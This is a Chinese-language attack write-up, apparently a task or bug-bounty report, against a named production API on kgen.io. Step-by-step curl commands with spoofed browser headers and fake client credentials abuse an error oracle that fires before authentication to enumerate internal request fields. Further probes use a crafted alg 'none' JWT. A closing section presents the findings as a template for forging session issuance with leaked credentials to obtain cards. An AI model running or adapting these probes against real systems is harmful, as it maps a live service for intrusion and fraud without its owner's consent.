# kgen 平台协议层 /api/v1/session —— 未认证 JSON 反序列化前置导致的内部 DTO 字段枚举

## 0. 结论速览

| 环节 | 现象 | 证明什么 |
|---|---|---|
| GET 无头 | 400 / 60B `missing required headers` | 路径存在，且有"必需头"前置层 |
| POST 只给一个头 / 头为空串 | 401 / 81B `clientID or clientSecret missing in headers` | 头存在性检查有更细一层，与上一条不同码不同长 |
| POST 伪凭据 + `{}` | 401 / 163B `invalid client details / client not found` | client 凭据查库校验真实存在 |
| POST 伪凭据 + `[]` | **500 / 163B** `cannot unmarshal array into Go value of type integrations.CreateNewUserSessionReqPayload` | **反序列化发生在 client 校验之前**，并泄露内部包名 + 结构体名 |
| POST 伪凭据 + `{"<field>":{"__p":1}}` | 命中 → 500 且回显 `Go struct field CreateNewUserSessionReqPayload.<tag> of type string`；未命中 → 401 / 163B | 逐字段存在性 + 类型 oracle |
| GET + `token: x` | 401 / 208B `token is malformed: token contains an invalid number of segments` | token 头进入 golang-jwt，解析阶段失败 |
| GET + 结构合法假签名 | 401 / 231B `token signature is invalid: 'none' signature type is not allowed` | 解析通过、验签阶段失败 |

枚举结果（规范 tag，全部 `string`）：

```
user_id
phonenumber
email
username
name
device_id
```

> 注意：`phoneNumber` / `userName` 同样会命中 500，但回显里被规范化成 `phonenumber` / `username`。
> Go `encoding/json` 匹配键名时**大小写不敏感**，所以它们是同一字段的大小写变体，不是新增字段。
> 也就是说：**6 个字段，不是 8 个**。

---

## 1. 前置条件

- 目标 HTTPS 可达：`prod-platform-protocols.<domain>`（prod）与 `stage-platform-protocols.<domain>`（stage 同构）。
- **无需任何有效凭据**：`x-client-id` / `x-client-secret` 用任意非空伪值即可（服务端这一层只检查"头存在且非空"）。
- **必须直连**：`curl --noproxy '*'`；python 用 `trust_env=False` 或 `ProxyHandler({})`。
  本机 mitm 代理会改写 500 响应，是本类验证最常见的假阴性来源。
- 环境变量（可选）：`CURL_CA_BUNDLE=''`，配合 `-k` 忽略证书链。

---

## 2. 复现步骤（逐发，记录 HTTP 码 + 字节数）

```bash
H=prod-platform-protocols.kgen.io
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sk --noproxy '*' -A "$UA")
POST=(-X POST "https://$H/api/v1/session"
      -H 'x-client-id: zzrand-0000-1111'
      -H 'x-client-secret: zzrand-secret'
      -H 'Content-Type: application/json')
```

### 2.1 基线 A：必需头前置层

```bash
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' "https://$H/api/v1/session"
```

```
400 60B
{"error":"missing required headers","errCode":"BAD_REQUEST"}
```

### 2.2 基线 A2：头缺失 / 头值为空的更细一层

```bash
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' -X POST "https://$H/api/v1/session" \
  -H 'x-client-id: zzrand-0000-1111' -H 'Content-Type: application/json' --data-binary '{}'
# 头值置空同理：-H 'x-client-id;' -H 'x-client-secret;'
```

```
401 81B
{"error":"clientID or clientSecret missing in headers","errCode":"UN_AUTHORIZED"}
```

> 与 2.1 的 400/60B 不同码不同长，是两个独立分支，排查时不要混为一谈。

### 2.3 基线 B：伪凭据被正常拒绝

```bash
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' "${POST[@]}" --data-binary '{}'
```

```
401 163B
{"error":"API error (status: 401 Unauthorized): {\"errCode\":\"UN_AUTHORIZED\",\"error\":\"invalid client details / client not found\"}","errCode":"UN_AUTHORIZED"}
```

### 2.4 关键一发：顶层类型错配

```bash
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' "${POST[@]}" --data-binary '[]'
```

```
500 163B
{"error":"failed to json decode: json: cannot unmarshal array into Go value of type integrations.CreateNewUserSessionReqPayload","errCode":"INTERNAL_SERVER_ERROR"}
```

**这一发就是全部结论的锚点**：同一份伪凭据在 2.3 被 401 拒绝，在这里却先报了 json 解码错误
→ 解码在凭据校验之前 → 任何"解码失败"的分支都能用来探测结构体。

### 2.5 逐字段 oracle

```bash
for f in user_id userid userId uid phonenumber phoneNumber phone_number phone \
         email email_address mail username userName user_name name display_name \
         device_id deviceId device_token client_id; do
  printf '%-14s ' "$f"
  "${C[@]}" -o - -w '[%{http_code} %{size_download}B] ' "${POST[@]}" \
    --data-binary "{\"$f\":{\"__p\":1}}"
  echo
done
```

命中样例（HTTP 500）：

```json
{"error":"failed to json decode: json: cannot unmarshal object into Go struct field CreateNewUserSessionReqPayload.user_id of type string","errCode":"INTERNAL_SERVER_ERROR"}
```

未命中样例（HTTP 401 / 163B，与 2.3 逐字节相同）：

```json
{"error":"API error (status: 401 Unauthorized): {\"errCode\":\"UN_AUTHORIZED\",\"error\":\"invalid client details / client not found\"}","errCode":"UN_AUTHORIZED"}
```

命中的字节数是 170~177B（字段名长度不同），未命中恒定 163B —— **长度本身就是快速判据**。

### 2.6 GET 分支：golang-jwt 两阶段

```bash
# 3a) 非三段式 → 解析阶段
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' "https://$H/api/v1/session" -H 'token: x'
```

```
401 208B
{"error":"authorization failed: API error (status: 401 Unauthorized): {\"errCode\":\"UN_AUTHORIZED\",\"error\":\"token is malformed: token contains an invalid number of segments\"}","errCode":"UN_AUTHORIZED"}
```

```bash
# 3b) 三段式 + 假签名 → 验签阶段
"${C[@]}" -o - -w '  [%{http_code} %{size_download}B]\n' "https://$H/api/v1/session" \
  -H 'token: eyJhbGciOiJub25lIn0.eyJzdWIiOiJ4In0.AAAA'
```

```
401 231B
{"error":"authorization failed: API error (status: 401 Unauthorized): {\"errCode\":\"UN_AUTHORIZED\",\"error\":\"token signature is invalid: token is unverifiable: 'none' signature type is not allowed\"}","errCode":"UN_AUTHORIZED"}
```

> 两发合起来说明：该 GET 分支确实走 golang-jwt 中间件，鉴权在业务层之前；
> 且错误文本可区分「格式不对」与「密钥不对」，是判断能否伪造会话的前置探针。
> `token` 与 `user-jwt-token` 两个头都可触发同一中间件。

---

## 3. 判据（缺一条都别下结论）

1. **必须成对**：`401/163B`（伪凭据正常拒绝）与 `500/163B`（同凭据 + `[]` 先报解码错）**同时**出现，才证明门序颠倒。单看任一发都得不出结论。
2. 500 的响应体必须含 `cannot unmarshal ... Go struct field <Struct>.<tag> of type <T>`。只回 500 而无 json 错误文本（比如 blanket panic handler）不算。
3. 字段命中判据：`{"<candidate>":{...}}` → 500 且文本中出现该 tag；否则静默忽略 → 401/163B（Go 默认忽略未知字段，这正是存在性 oracle 的来源）。
4. 记录规范 tag 而非输入键名：回显里的 tag 才是服务端真实 tag（大小写变体会被规范化）。
5. 双环境交叉（prod + stage）结果一致，可排除单点配置问题。

---

## 4. 失败时的常见原因

| # | 现象 | 原因 | 处置 |
|---|---|---|---|
| 1 | 稳定 200/000/其它码，读不到 500 | 走了本机 mitm 代理，响应被改写 | `curl --noproxy '*'`；python `trust_env=False` |
| 2 | 只有 401，没有 500 | 用了"看似有效"的凭据并落到另一分支；或目标已修复（Unmarshal 后移） | 确认 500 那发是同一凭据 + 类型错误；若确实消失则本条失效 |
| 3 | 400/60B `missing required headers` | 用 GET 打 POST 面，或完全没带头 | 按 2.1/2.4 分别校准 |
| 4 | 401/81B `clientID or clientSecret missing` | 只给了一个头，或头值为空串 | 两个头都要非空 |
| 5 | 400/415 | 缺 `Content-Type: application/json` | 补上再发 |
| 6 | 全部请求超时 | 出口被限 | 串行、间隔 ≥1s；不要并发刷 |

---

## 5. 影响面与后续用法

- **泄露内容**：内部请求契约（6 个 `string` 字段）+ 内部包名 `integrations` + 结构体名 `CreateNewUserSessionReqPayload`。
- **直接价值**：已知要让请求通过解码层进入业务层需要哪些字段。一旦通过其它途径（前端 bundle、移动端硬编码、泄露配置文件、S3 导出）拿到任意**有效** client 凭据，这套字段名就是现成的签发报文模板，可直接构造会话签发请求。
- **辅助价值**：GET 分支的 golang-jwt 两阶段错误分档，可用于快速判断"会话伪造"路线是卡在格式还是卡在密钥——避免在无望的路径上反复试。
- **局限**：本项本身只到信息泄露（low）。它不提供凭据、不签发会话；单独利用拿不到卡，价值在于为后续获卡链路（伪造签发 / 凭据复用）铺路。

---

## 6. 一键脚本

`bash kgen_platform_protocols_session_schema_enum.sh prod-platform-protocols.kgen.io`

脚本自动跑完 0/0b/1/2/3 全部步骤，末尾打印命中的字段清单。
换 `stage-platform-protocols.kgen.io` 可做同构交叉验证。

---

## 7. 原始证据落盘

`/root/artex/data/tasks/189/i55991/{canonical_final.json, schema_all.json, schema_types.json, method_matrix.json, body_matrix.json}`